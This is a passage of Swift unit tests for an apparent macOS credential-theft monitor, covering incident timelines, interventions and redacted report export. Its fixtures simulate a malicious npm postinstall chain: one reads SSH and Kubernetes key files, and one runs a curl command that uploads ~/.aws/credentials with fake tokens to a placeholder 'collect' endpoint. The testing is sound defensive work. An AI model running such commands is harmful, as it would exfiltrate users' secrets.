import AppKit
import SwiftUI
import XCTest
@testable import ThieftBlock

final class IncidentResponseTests: XCTestCase {
    private let appleSig = CodeSignatureSummary(
        isSigned: true,
        isValid: true,
        isApplePlatformBinary: true,
        bundleID: "com.apple.system",
        cdHash: "cdhash:apple-bin"
    )

    private let unsignedSig = CodeSignatureSummary(
        isSigned: false,
        isValid: false,
        isApplePlatformBinary: false,
        cdHash: "sha256:deadbeef99887766"
    )

    private func makeMultiStageBurst(base: Date = Date(timeIntervalSince1970: 1_766_600_000)) -> [AccessEvent] {
        let terminal = AncestorProcess(
            pid: 500,
            name: "Terminal",
            executablePath: "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal",
            startTimeMicroseconds: 1_766_590_000_000_000
        )
        let zsh = AncestorProcess(
            pid: 510,
            name: "zsh",
            executablePath: "/bin/zsh",
            startTimeMicroseconds: 1_766_590_100_000_000,
            isInteractiveShell: true
        )
        let postinstall = AncestorProcess(
            pid: 8100,
            name: "node",
            executablePath: "/opt/homebrew/bin/node",
            scriptPath: "/tmp/pkg/postinstall.js",
            startTimeMicroseconds: 1_766_600_000_100_000
        )
        let chain = [terminal, zsh, postinstall]

        let sshStep = AccessEvent(
            timestamp: base.addingTimeInterval(0.0),
            actor: ProcessInfoRecord(
                pid: 8101,
                ppid: 8100,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["/bin/cat", "/Users/test/.ssh/id_ed25519"],
                ancestry: chain,
                codeSignature: appleSig,
                supplyChainManager: "npm",
                startTimeMicroseconds: 1_766_600_000_200_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys (.ssh)",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            operation: "reads",
            verdict: .stopped,
            threatKind: .supplyChainScript,
            reason: "Supply-chain script read SSH key",
            detectionLayer: "EVFILT_PROC/Exec",
            intervention: .killSent
        )

        var chromeStep = AccessEvent(
            timestamp: base.addingTimeInterval(1.25),
            actor: ProcessInfoRecord(
                pid: 8102,
                ppid: 8100,
                executablePath: "/tmp/pkg/stealer",
                processName: "stealer",
                arguments: ["/tmp/pkg/stealer", "--token", "ghp_1234567890abcdefghijklmnopQRSTUV"],
                suspiciousFlags: ["DYLD_INSERT_LIBRARIES"],
                ancestry: chain,
                codeSignature: unsignedSig,
                supplyChainManager: "npm",
                startTimeMicroseconds: 1_766_600_001_250_000
            ),
            vaultID: "browser.chrome",
            vaultName: "Google Chrome",
            vaultCategory: .browser,
            touchedPath: "/Users/test/Library/Application Support/Google/Chrome/Default/Cookies",
            operation: "open file observed",
            verdict: .held,
            threatKind: .codeInjectionOrFlagAbuse,
            reason: "Observed open with token=superSecretInlineValue",
            detectionLayer: "VNode/libproc",
            isProcessCurrentlyHeld: false,
            resolutionNote: "Watchdog note bearer InlineSecretBearerToken999",
            intervention: .stopSent
        )
        // Unconfirmed stop (status 2 = SRUN, suspensionConfirmedAtMs == nil)
        chromeStep.holdEvidence = HoldEvidence(stopSentAtMs: 1_766_600_001_260, status: 2)

        let decoyStep = AccessEvent(
            timestamp: base.addingTimeInterval(2.5),
            actor: ProcessInfoRecord(
                pid: 8103,
                ppid: 8100,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["/bin/cat", "/Users/test/.aws-prod-canary/credentials"],
                ancestry: chain,
                codeSignature: appleSig,
                supplyChainManager: "npm",
                startTimeMicroseconds: 1_766_600_002_500_000
            ),
            vaultID: "canary.honeypot",
            vaultName: "Canary Decoy",
            vaultCategory: .canaryTrap,
            touchedPath: "/Users/test/.aws-prod-canary/credentials",
            operation: "open file observed",
            verdict: .alertOnly,
            threatKind: .canaryTripwire,
            reason: "Touched decoy canary",
            detectionLayer: "VNode/libproc",
            intervention: .alertOnly
        )

        var awsUploadStep = AccessEvent(
            timestamp: base.addingTimeInterval(3.75),
            actor: ProcessInfoRecord(
                pid: 8104,
                ppid: 8100,
                executablePath: "/usr/bin/curl",
                processName: "curl",
                arguments: [
                    "/usr/bin/curl",
                    "-H", "Authorization: Bearer live-jwt-secret-value",
                    "--password", "my-raw-password-value",
                    "-F", "key=AKIA1234567890ABCDEF",
                    "-F", "file=@/Users/test/.aws/credentials",
                    "https://example.invalid/collect"
                ],
                ancestry: chain,
                codeSignature: appleSig,
                supplyChainManager: "npm",
                startTimeMicroseconds: 1_766_600_003_750_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS & S3 Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            operation: "transfers",
            verdict: .held,
            threatKind: .heuristicDataLeak,
            reason: "Outbound upload command",
            detectionLayer: "CLI Guard",
            isProcessCurrentlyHeld: true,
            intervention: .suspended
        )
        // Confirmed suspension (status 4 = SSTOP)
        awsUploadStep.holdEvidence = HoldEvidence(stopSentAtMs: 1_766_600_003_760, status: 4)

        let deniedKubeStep = AccessEvent(
            timestamp: base.addingTimeInterval(4.0),
            actor: ProcessInfoRecord(
                pid: 8105,
                ppid: 8100,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["/bin/cat", "/Users/test/.kube/config"],
                ancestry: chain,
                codeSignature: appleSig,
                supplyChainManager: "npm",
                startTimeMicroseconds: 1_766_600_004_000_000
            ),
            vaultID: "shell.kube",
            vaultName: "Kubernetes (.kube)",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.kube/config",
            operation: "opens",
            verdict: .stopped,
            threatKind: .unauthorizedVaultAccess,
            reason: "Denied pre-open",
            detectionLayer: "EndpointSecurity",
            intervention: .openDenied
        )

        // Stored newest-first in accessLog
        return [deniedKubeStep, awsUploadStep, decoyStep, chromeStep, sshStep]
    }

    func testInvestigationPresentsChronologicalTimelineAncestrySignaturesVaultsOutcomesAndContextRecovery() throws {
        let feed = makeMultiStageBurst()
        let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: feed).first)
        let investigation = IncidentInvestigation(incident: incident)

        // 1. Chronological oldest-first timeline with relative offsets and all 5 supporting events intact
        XCTAssertEqual(investigation.timelineSteps.count, 5)
        XCTAssertEqual(investigation.timelineSteps.map(\.stepNumber), [1, 2, 3, 4, 5])
        XCTAssertEqual(investigation.timelineSteps.map(\.offsetSeconds), [0.0, 1.25, 2.5, 3.75, 4.0])
        XCTAssertEqual(investigation.timelineSteps.first?.event.vaultID, "shell.ssh")
        XCTAssertEqual(investigation.timelineSteps.last?.event.vaultID, "shell.kube")

        // 2. Intervention breakdown distinguishes confirmed SSTOP, unconfirmed SIGSTOP, SIGKILL, openDenied, and alertOnly
        let bd = investigation.interventionBreakdown
        XCTAssertEqual(bd.totalEvents, 5)
        XCTAssertEqual(bd.killSentCount, 1)
        XCTAssertEqual(bd.unconfirmedStopSentCount, 1)
        XCTAssertEqual(bd.confirmedSuspensionCount, 1)
        XCTAssertEqual(bd.observedWithoutSignalCount, 1)
        XCTAssertEqual(bd.openDeniedCount, 1)
        XCTAssertEqual(bd.activePendingHoldCount, 1)

        // 3. Unresolved exposure includes reactive user-space vaults, excludes synthetic decoy and pre-open denied vault
        XCTAssertEqual(investigation.exposure.exposedVaultIDs, ["shell.ssh", "browser.chrome", "shell.aws"])
        XCTAssertFalse(investigation.exposure.exposedVaultIDs.contains("canary.honeypot"))
        XCTAssertFalse(investigation.exposure.exposedVaultIDs.contains("shell.kube"))
        XCTAssertTrue(investigation.exposure.hasDecoyTouch)
        XCTAssertTrue(investigation.exposure.hasOutboundNetworkSignal)
        XCTAssertFalse(investigation.exposure.hasObservedNetworkSocket)
        XCTAssertTrue(incident.evidenceNote(lang: .english).contains("cannot establish whether data was read"))
        XCTAssertTrue(investigation.exposure.explanation(lang: .english).contains("do not confirm data left the Mac"))

        // 4. Ancestry & Signatures inventory
        XCTAssertEqual(investigation.ancestryChains.count, 5)
        XCTAssertTrue(investigation.ancestryChains.allSatisfy { $0.displayChain.contains("node (postinstall.js) [PID 8100]") })
        XCTAssertEqual(investigation.signatures.count, 3) // cat, stealer, curl
        let stealerSig = try XCTUnwrap(investigation.signatures.first { $0.processName == "stealer" })
        XCTAssertEqual(stealerSig.suspiciousFlags, ["DYLD_INSERT_LIBRARIES"])
        XCTAssertEqual(stealerSig.supplyChainManager, "npm")
        XCTAssertFalse(stealerSig.codeSignature.isSigned)

        // 5. Context-specific recovery steps cover pending hold, SSH keys, AWS cloud credentials, Chrome sessions, signatures/packages, persistence, and trust rules
        let stepKinds = Set(investigation.recoverySteps.map(\.kind))
        XCTAssertTrue(stepKinds.contains(.decidePendingHolds))
        XCTAssertTrue(stepKinds.contains(.rotateSSHAndAgent))
        XCTAssertTrue(stepKinds.contains(.rotateCloudAndTokens))
        XCTAssertTrue(stepKinds.contains(.revokeBrowserSessions))
        XCTAssertTrue(stepKinds.contains(.verifySignaturesAndPackages))
        XCTAssertTrue(stepKinds.contains(.checkPersistenceAndStartup))
        XCTAssertTrue(stepKinds.contains(.reviewTrustRules))
        XCTAssertEqual(investigation.recoverySteps.first { $0.kind == .verifySignaturesAndPackages }?.destinationTab, .signatures)
        XCTAssertEqual(investigation.recoverySteps.first { $0.kind == .checkPersistenceAndStartup }?.destinationTab, .startup)
        // No messaging vault was touched, so messaging session step must not be added
        XCTAssertFalse(stepKinds.contains(.reviewMessagingSessions))
    }

    func testSharingReportSeparatesFileKindsWithoutDisclosingNames() throws {
        var signature = appleSig
        signature.bundleID = "com.apple.sharingd"
        let actor = ProcessInfoRecord(pid: 1262, ppid: 1, executablePath: "/usr/libexec/sharingd",
                                      processName: "sharingd", codeSignature: signature, startTimeMicroseconds: 12345)
        let names = [".fl34AC2A0A", "login.keychain-db.sb-49edacb7-HPILCH"]
        let events = names.map { name in
            AccessEvent(actor: actor, vaultID: "pm.keychain", vaultName: "Keychain", vaultCategory: .passwordManager,
                        touchedPath: "/Users/private/Library/Keychains/" + name, operation: "open file observed",
                        verdict: .held, threatKind: .unauthorizedVaultAccess, reason: "private",
                        detectionLayer: "VNode/libproc", intervention: .protectedSystemProcess)
        }
        let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: events).first)
        let exporter = IncidentReportExporter(IncidentInvestigation(incident: incident), lang: .english)
        let contexts = exporter.report.timeline.map(\.context)
        XCTAssertEqual(Set(contexts.compactMap(\.keychainFileKind)), ["lock_candidate", "temporary_candidate"])
        let context = try XCTUnwrap(contexts.first)
        XCTAssertEqual(context.systemTool, "sharingd")
        XCTAssertEqual(context.parentPID, 1)
        XCTAssertEqual(context.signingIdentifier, "com.apple.sharingd")
        XCTAssertEqual(context.applePlatformBinary, true)
        XCTAssertEqual(context.interventionCode, "protectedSystemProcess")
        XCTAssertEqual(context.detectionLayer, "VNode/libproc")
        for output in [exporter.text(), String(decoding: try exporter.json(), as: UTF8.self)] {
            XCTAssertTrue(output.contains("com.apple.sharingd"))
            for secret in names + ["private"] { XCTAssertFalse(output.contains(secret)) }
        }
    }

    @MainActor
    func testRedactedReportExportScrubsSecretsInJSONAndTextAcrossLanguages() throws {
        let tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ThieftBlock-RespExport-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let coordinator = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: tempDir.appendingPathComponent("storage", isDirectory: true),
            autoStartMonitoring: false
        )

        var feed = makeMultiStageBurst(base: Date())
        feed[1].actor.arguments += ["--user", "demo:FixtureOnlyXYZ"]
        feed[1].actor.sshAuthSockPath = "/tmp/FixtureOnlyXYZ"
        feed[1].actor.suspiciousFlags.append("FixtureOnlyXYZ")
        feed[1].actor.processName = "FixtureOnlyXYZ"
        feed[1].actor.codeSignature.bundleID = "com.apple.FixtureOnlyXYZ"
        feed[1].detectionLayer = "FixtureOnlyXYZ"
        feed[1].touchedPath = "/Users/test/FixtureOnlyXYZ"
        feed[0].vaultName = "FixtureOnlyXYZ"
        feed[0].vaultID = "custom.FixtureOnlyXYZ"
        for event in feed.reversed() { coordinator.ingestDetectedEvent(event) }
        let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: feed).first)
        let resolvedDate = Date()
        coordinator.markIncidentResolved(incident, at: resolvedDate)

        let rawSecrets = [
            "FixtureOnlyXYZ", "postinstall.js", "/Users/test", "example.invalid",
            "ghp_1234567890abcdefghijklmnopQRSTUV",
            "superSecretInlineValue",
            "InlineSecretBearerToken999",
            "live-jwt-secret-value",
            "my-raw-password-value",
            "AKIA1234567890ABCDEF"
        ]

        let decoder = JSONDecoder()
        decoder.dateDecodingStrategy = .iso8601

        for lang in [ResolvedLanguage.english, .polish] {
            let investigation = IncidentInvestigation(incident: incident, resolvedEvents: coordinator.resolvedIncidentEvents)
            let exporter = IncidentReportExporter(investigation, lang: lang, generatedAt: resolvedDate)
            let jsonData = try exporter.json()
            let jsonString = try XCTUnwrap(String(data: jsonData, encoding: .utf8))
            for secret in rawSecrets {
                XCTAssertFalse(jsonString.contains(secret), "JSON export leaked secret \(secret) in \(lang)")
            }

            let decoded = try decoder.decode(IncidentReportExporter.Report.self, from: jsonData)
            XCTAssertEqual(decoded.schemaVersion, 4)
            XCTAssertEqual(decoded.resolutionStatus, "resolved")
            XCTAssertEqual(decoded.timeline.count, 5)
            XCTAssertEqual(decoded.timeline.first?.context.systemTool, "cat")
            XCTAssertNil(decoded.timeline[1].context.systemTool)
            XCTAssertEqual(decoded.timeline.map(\.context.vault), ["shell.ssh", "browser.chrome", "decoy-3", "shell.aws", "custom-5"])
            XCTAssertEqual(decoded.timeline.filter { $0.context.pending == true }.count, 1)
            XCTAssertEqual(decoded.recommendations?.count, 1, "Only the pending decision still needs action")

            let textReport = exporter.text()
            for secret in rawSecrets {
                XCTAssertFalse(textReport.contains(secret), "Text export leaked secret \(secret) in \(lang)")
            }
            XCTAssertTrue(textReport.contains("8104"))
            XCTAssertFalse(jsonString.contains("\"arguments\""))
        }
    }

    @MainActor
    func testMarkIncidentResolvedDoesNotApproveAppOrResolveActiveHoldAndFlagsNewBurstActivity() throws {
        let tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ThieftBlock-RespHold-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let interceptor = ProcessInterceptor()
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: tempDir.appendingPathComponent("storage", isDirectory: true),
            interceptor: interceptor,
            autoStartMonitoring: false
        )
        defer {
            coordinator.stopMonitoring()
        }

        // Launch and freeze a real child process to verify active holds remain untouched
        let child = Process()
        child.executableURL = URL(fileURLWithPath: "/bin/sleep")
        child.arguments = ["30"]
        try child.run()
        let livePID = child.processIdentifier
        defer {
            _ = interceptor.resumeProcess(pid: livePID)
            if child.isRunning { child.terminate() }
        }

        let stamp = try XCTUnwrap(ProcessInspector.queryActivityStamp(for: livePID))
        let birthUs = stamp.startSec * 1_000_000 + stamp.startUsec
        XCTAssertEqual(interceptor.holdProcess(pid: livePID, processName: "sleep", executablePath: "/bin/sleep"), .held)
        XCTAssertTrue(interceptor.isProcessSuspended(pid: livePID))

        let now = Date()
        let firstObs = AccessEvent(
            timestamp: now,
            actor: ProcessInfoRecord(
                pid: livePID,
                executablePath: "/bin/sleep",
                processName: "sleep",
                codeSignature: appleSig,
                startTimeMicroseconds: birthUs
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.ssh/id_ed25519",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Observed"
        )
        let heldObs = AccessEvent(
            timestamp: now.addingTimeInterval(1.0),
            actor: ProcessInfoRecord(
                pid: livePID,
                executablePath: "/bin/sleep",
                processName: "sleep",
                codeSignature: appleSig,
                startTimeMicroseconds: birthUs
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.aws/credentials",
            verdict: .held,
            threatKind: .unauthorizedVaultAccess,
            reason: "Paused",
            isProcessCurrentlyHeld: true,
            intervention: .suspended
        )

        coordinator.ingestDetectedEvent(firstObs)
        coordinator.ingestDetectedEvent(heldObs)

        let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: coordinator.accessLog).first)
        XCTAssertEqual(incident.resolutionStatus(in: coordinator.resolvedIncidentEvents), .open)
        XCTAssertEqual(coordinator.pendingHeldEvents.count, 1)

        // Mark incident resolved
        let resolvedAt = now.addingTimeInterval(2.0)
        coordinator.markIncidentResolved(incident, at: resolvedAt)

        XCTAssertEqual(incident.resolutionStatus(in: coordinator.resolvedIncidentEvents), .resolved(at: resolvedAt))
        // 1. Must NOT create any trust rule / approve the app
        XCTAssertTrue(coordinator.trustRules.isEmpty)
        // 2. Must NOT resume, kill, or dismiss the active held process
        XCTAssertEqual(coordinator.pendingHeldEvents.map(\.id), [heldObs.id])
        XCTAssertEqual(coordinator.accessLog.first(where: { $0.id == heldObs.id })?.isProcessCurrentlyHeld, true)
        XCTAssertTrue(interceptor.currentlyHeldPIDs().contains(livePID))
        XCTAssertTrue(interceptor.isProcessSuspended(pid: livePID))

        // 3. New activity joining the same burst transitions status to .partiallyReviewed (not silently resolved)
        let followUpObs = AccessEvent(
            timestamp: now.addingTimeInterval(3.0),
            actor: ProcessInfoRecord(
                pid: livePID,
                executablePath: "/bin/sleep",
                processName: "sleep",
                codeSignature: appleSig,
                startTimeMicroseconds: birthUs
            ),
            vaultID: "shell.kube",
            vaultName: "Kubernetes",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.kube/config",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "New unreviewed observation"
        )
        coordinator.ingestDetectedEvent(followUpObs)

        let updatedIncident = try XCTUnwrap(IncidentCorrelator.correlate(events: coordinator.accessLog).first)
        XCTAssertEqual(updatedIncident.events.count, 3)
        XCTAssertFalse(updatedIncident.isResolved(in: coordinator.resolvedIncidentEvents))
        XCTAssertEqual(
            updatedIncident.resolutionStatus(in: coordinator.resolvedIncidentEvents),
            .partiallyReviewed(reviewedCount: 2, totalCount: 3, lastResolvedAt: resolvedAt)
        )

        // Reopen resets all supporting events back to .open
        coordinator.reopenIncident(updatedIncident)
        XCTAssertEqual(updatedIncident.resolutionStatus(in: coordinator.resolvedIncidentEvents), .open)
    }

    @MainActor
    func testResolutionSurvivesRestartReconcilesWithRetentionAndClearsOnPurge() throws {
        let tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ThieftBlock-RespLifecycle-\(UUID().uuidString)", isDirectory: true)
        let storageDir = tempDir.appendingPathComponent("storage", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let now = Date()
        let oldTime = now.addingTimeInterval(-4 * 24 * 3600) // 4 days ago
        let recentTime = now.addingTimeInterval(-1800)       // 30 minutes ago

        func makePair(at start: Date, pid: Int32, birth: UInt64) -> [AccessEvent] {
            [0.0, 1.0].map { delta in
                AccessEvent(
                    timestamp: start.addingTimeInterval(delta),
                    actor: ProcessInfoRecord(
                        pid: pid,
                        executablePath: "/bin/cat",
                        processName: "cat",
                        codeSignature: appleSig,
                        startTimeMicroseconds: birth
                    ),
                    vaultID: delta == 0 ? "shell.ssh" : "shell.aws",
                    vaultName: delta == 0 ? "SSH Keys" : "AWS Credentials",
                    vaultCategory: .shellCredential,
                    touchedPath: "\(tempDir.path)/secret-\(pid)-\(Int(delta))",
                    verdict: .watched,
                    threatKind: .unauthorizedVaultAccess,
                    reason: "Watch Only"
                )
            }
        }

        let oldPair = makePair(at: oldTime, pid: 2100, birth: 1_766_100_000_000_000)
        let recentPair = makePair(at: recentTime, pid: 2200, birth: 1_766_600_000_000_000)

        do {
            let coordinator = ProtectionCoordinator(
                homeDirectory: tempDir.path,
                storageDirectory: storageDir,
                autoStartMonitoring: false
            )
            coordinator.activityLogRetention = .forever
            for ev in oldPair + recentPair {
                coordinator.ingestDetectedEvent(ev)
            }
            let correlated = IncidentCorrelator.correlate(events: coordinator.accessLog)
            XCTAssertEqual(correlated.count, 2)
            for inc in correlated {
                coordinator.markIncidentResolved(inc, at: now)
                coordinator.setRecoveryCheck("verify_activity", completed: true, for: inc)
            }
            XCTAssertEqual(coordinator.resolvedIncidentEvents.count, 4)
            coordinator.flushActivityHistory()
        }

        // 1. Restart: verify encrypted ActivityHistory restores resolution state across restart
        let restarted = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: storageDir,
            autoStartMonitoring: false
        )
        XCTAssertEqual(restarted.accessLog.count, 4)
        XCTAssertEqual(restarted.resolvedIncidentEvents.count, 4)
        XCTAssertEqual(restarted.recoveryChecks.count, 2)
        let restoredIncidents = IncidentCorrelator.correlate(events: restarted.accessLog)
        XCTAssertEqual(restoredIncidents.count, 2)
        XCTAssertTrue(restoredIncidents.allSatisfy { $0.isResolved(in: restarted.resolvedIncidentEvents) })

        // 2. Retention: tightening retention to 3 days evicts the 4-day-old incident AND its resolution UUIDs
        restarted.activityLogRetention = .threeDays
        restarted.pruneAccessLog(now: now)
        XCTAssertEqual(restarted.accessLog.count, 2)
        XCTAssertEqual(Set(restarted.resolvedIncidentEvents.keys), Set(recentPair.map(\.id)))
        XCTAssertEqual(restarted.recoveryChecks.count, 1)
        let survivingIncidents = IncidentCorrelator.correlate(events: restarted.accessLog)
        XCTAssertEqual(survivingIncidents.count, 1)
        XCTAssertTrue(survivingIncidents[0].isResolved(in: restarted.resolvedIncidentEvents))
        restarted.flushActivityHistory()

        // 3. Purge: clears events, markers, and resolvedIncidentEvents on memory and disk while preserving active holds
        let activeHeld = AccessEvent(
            timestamp: now,
            actor: ProcessInfoRecord(
                pid: 9991,
                executablePath: "/bin/cat",
                processName: "cat",
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_601_000_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.ssh/id_rsa",
            verdict: .held,
            threatKind: .unauthorizedVaultAccess,
            reason: "Held",
            isProcessCurrentlyHeld: true,
            intervention: .suspended
        )
        restarted.ingestDetectedEvent(activeHeld)
        restarted.purgeActivityLog()
        restarted.markIncidentResolved(survivingIncidents[0])
        restarted.setRecoveryCheck("verify_activity", completed: true, for: survivingIncidents[0])
        XCTAssertTrue(restarted.recoveryChecks.isEmpty)

        XCTAssertEqual(restarted.accessLog.map(\.id), [activeHeld.id])
        XCTAssertTrue(restarted.activityMarkers.isEmpty)
        XCTAssertTrue(restarted.resolvedIncidentEvents.isEmpty)

        let afterPurgeReload = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: storageDir,
            autoStartMonitoring: false
        )
        XCTAssertTrue(afterPurgeReload.resolvedIncidentEvents.isEmpty)
    }

    func testReviewedKeychainCommandsAreCompactAndDoNotAskForAnotherReview() throws {
        let base = Date(timeIntervalSince1970: 1_766_600_000)
        let chain = makeMultiStageBurst()[0].actor.ancestry
        var signature = appleSig
        signature.cdHash = String(repeating: "a", count: 40)
        func lookup(_ i: Int) -> AccessEvent {
            let actor = ProcessInfoRecord(pid: Int32(200 + i), ppid: 8100, executablePath: "/usr/bin/security",
                                          processName: "security", ancestry: chain, codeSignature: signature,
                                          startTimeMicroseconds: 1_766_600_000_000_000 + UInt64(i))
            var event = AccessEvent(
                timestamp: base.addingTimeInterval(Double(i * 5)), actor: actor,
                vaultID: "pm.keychain", vaultName: "Keychain", vaultCategory: .passwordManager,
                touchedPath: "Keychain", verdict: .held, threatKind: .unauthorizedVaultAccess,
                reason: "Synthetic", detectionLayer: "CLI Guard", intervention: .resumeSent
            )
            event.holdEvidence = HoldEvidence(stopSentAtMs: 1_766_600_000_000, status: 4)
            event.verdict = .allowed
            return event
        }
        let events = [lookup(2), lookup(1)]
        let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: events).first)
        let investigation = IncidentInvestigation(incident: incident)
        let reviewed = investigation.withStatus(.resolved(at: base.addingTimeInterval(20)))
        for lang in [ResolvedLanguage.english, .polish] {
            let exporter = IncidentReportExporter(reviewed, lang: lang)
            let data = try exporter.json()
            let json = String(decoding: data, as: UTF8.self)
            let text = exporter.text()
            let group = try XCTUnwrap(exporter.report.timeline.first)
            XCTAssertEqual(exporter.report.timeline.count, 1)
            XCTAssertEqual(group.context.suspensionConfirmed, true)
            XCTAssertEqual(group.context.ancestorPIDs, chain.map(\.pid))
            XCTAssertEqual(group.events.map(\.pid), [201, 202])
            XCTAssertEqual(group.events.map(\.timestamp), events.reversed().map(\.timestamp))
            XCTAssertNil(exporter.report.recommendations)
            XCTAssertNil(exporter.report.signals)
            XCTAssertTrue(exporter.report.evidenceNote.contains(lang == .english ? "Keychain" : "Pęku kluczy"))
            for output in [json, text, incident.formattedIncidentReport(lang: lang)] {
                XCTAssertFalse(output.contains("requires review"))
                XCTAssertFalse(output.contains("wymaga sprawdzenia"))
                XCTAssertFalse(output.contains("unresolved"))
            }
            XCTAssertEqual(text.components(separatedBy: "pm.keychain").count, 2)
            XCTAssertFalse(json.contains("\"outcomes\""))
            XCTAssertFalse(json.contains("\"pending\""))
            XCTAssertLessThan(data.count, 1055, "The matching two-event fixture should be less than half the 2110-byte schema 2 sample")
            print("Compact Keychain report (\(lang)): \(data.count) bytes")
        }
        let partial = investigation.withStatus(.partiallyReviewed(reviewedCount: 1, totalCount: 2, lastResolvedAt: base))
        XCTAssertNotNil(IncidentReportExporter(partial, lang: .english).report.recommendations)
    }

    func testReportFileAndClipboardUseSameProjectionAndWriteFailuresPropagate() async throws {
        let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: makeMultiStageBurst()).first)
        let store = IncidentInvestigationStore()
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        let file = folder.appendingPathComponent("report.json")
        do {
            _ = try await store.export(incident, status: .open, lang: .english, json: true, destination: file)
            XCTFail("A missing report directory must fail")
        } catch let error as CocoaError {
            XCTAssertEqual(error.code, .fileNoSuchFile)
        }
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        _ = try await store.export(incident, status: .open, lang: .english, json: true, destination: file)
        let json = try String(contentsOf: file, encoding: .utf8)
        let copied = try await store.export(incident, status: .open, lang: .english, json: false, destination: nil)
        for report in [json, try XCTUnwrap(copied)] {
            XCTAssertTrue(report.contains("shell.ssh"))
            XCTAssertFalse(report.contains("postinstall.js"))
            XCTAssertFalse(report.contains("my-raw-password-value"))
        }
    }

    func testMixedPathEvidenceAndPendingFailure() throws {
        var events = makeMultiStageBurst()
        events[0].vaultID = events[4].vaultID
        events[1].intervention = .failed
        let model = IncidentInvestigation(incident: try XCTUnwrap(IncidentCorrelator.correlate(events: events).first))
        XCTAssertFalse(model.exposure.exposedPaths.contains(events[0].touchedPath))
        XCTAssertTrue(model.exposure.exposedPaths.contains(events[4].touchedPath))
        let vault = try XCTUnwrap(model.affectedVaults.first { $0.id == events[0].vaultID })
        XCTAssertEqual(vault.pathAssessments[events[0].touchedPath], .denied)
        XCTAssertEqual(vault.pathAssessments[events[4].touchedPath], .intent)
        XCTAssertTrue(model.timelineSteps[3].outcomeExplanation(lang: .english).contains("pending"))
        XCTAssertEqual(model.interventionBreakdown.activePendingHoldCount, 1)
        XCTAssertFalse(model.recoverySteps.contains { $0.title(lang: .english) == "Prioritize SSH key review" })
    }

    func testReviewFiltersAndCacheInvalidation() async throws {
        var events = makeMultiStageBurst()
        let timeline = ActivityTimeline()
        let store = IncidentInvestigationStore()
        var query = ActivityQuery(revision: 1, filter: .newActivity, correlateIncidents: false)
        var resolved = [events[0].id: Date()]
        let partial = await timeline.page(for: query, events: events, markers: [], resolved: resolved)
        let first = try XCTUnwrap(partial.index.incident(for: events[0].id))
        XCTAssertEqual(partial.positions.count, events.count)
        let original = await store.prepare(first)
        query.filter = .resolved
        for event in events { resolved[event.id] = Date() }
        let reviewed = await timeline.page(for: query, events: events, markers: [], resolved: resolved)
        XCTAssertEqual(reviewed.positions.count, events.count)
        let same = try XCTUnwrap(reviewed.index.incident(for: events[0].id))
        XCTAssertTrue(same.evidence === original.incident.evidence)
        query.filter = .unresolved
        let hidden = await timeline.page(for: query, events: events, markers: [], resolved: resolved)
        XCTAssertTrue(hidden.items.isEmpty)
        events[1].intervention = .resumeSent
        events[1].isProcessCurrentlyHeld = false
        let updated = await timeline.page(for: ActivityQuery(revision: 2), events: events, markers: [])
        let changed = try XCTUnwrap(updated.index.incident(for: events[0].id))
        let rebuilt = await store.prepare(changed)
        XCTAssertEqual(rebuilt.interventionBreakdown.activePendingHoldCount, 0)
    }

    func testLargeRepeatedBurstAndDistinctPaths() async throws {
        let seed = makeMultiStageBurst()[4]
        for distinct in [false, true] {
            let events = (0..<10_000).map { i in
                var event = seed
                event.id = UUID()
                if distinct { event.touchedPath = "/tmp/fixture-\(i)" }
                return event
            }
            let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: events).first)
            let store = IncidentInvestigationStore()
            let start = ContinuousClock.now
            let model = await store.prepare(incident)
            print("RESPONSE 10k distinct=\(distinct): \(start.duration(to: .now))")
            XCTAssertEqual(model.exposure.exposedPaths.count, distinct ? events.count : 1)
            XCTAssertEqual(model.timelineSteps.count, events.count)
        }
    }

    @MainActor
    func testHostedIncidentInvestigationViewRendersInEnglishAndPolishWithoutSideEffects() async throws {
        let tempDir = FileManager.default.temporaryDirectory
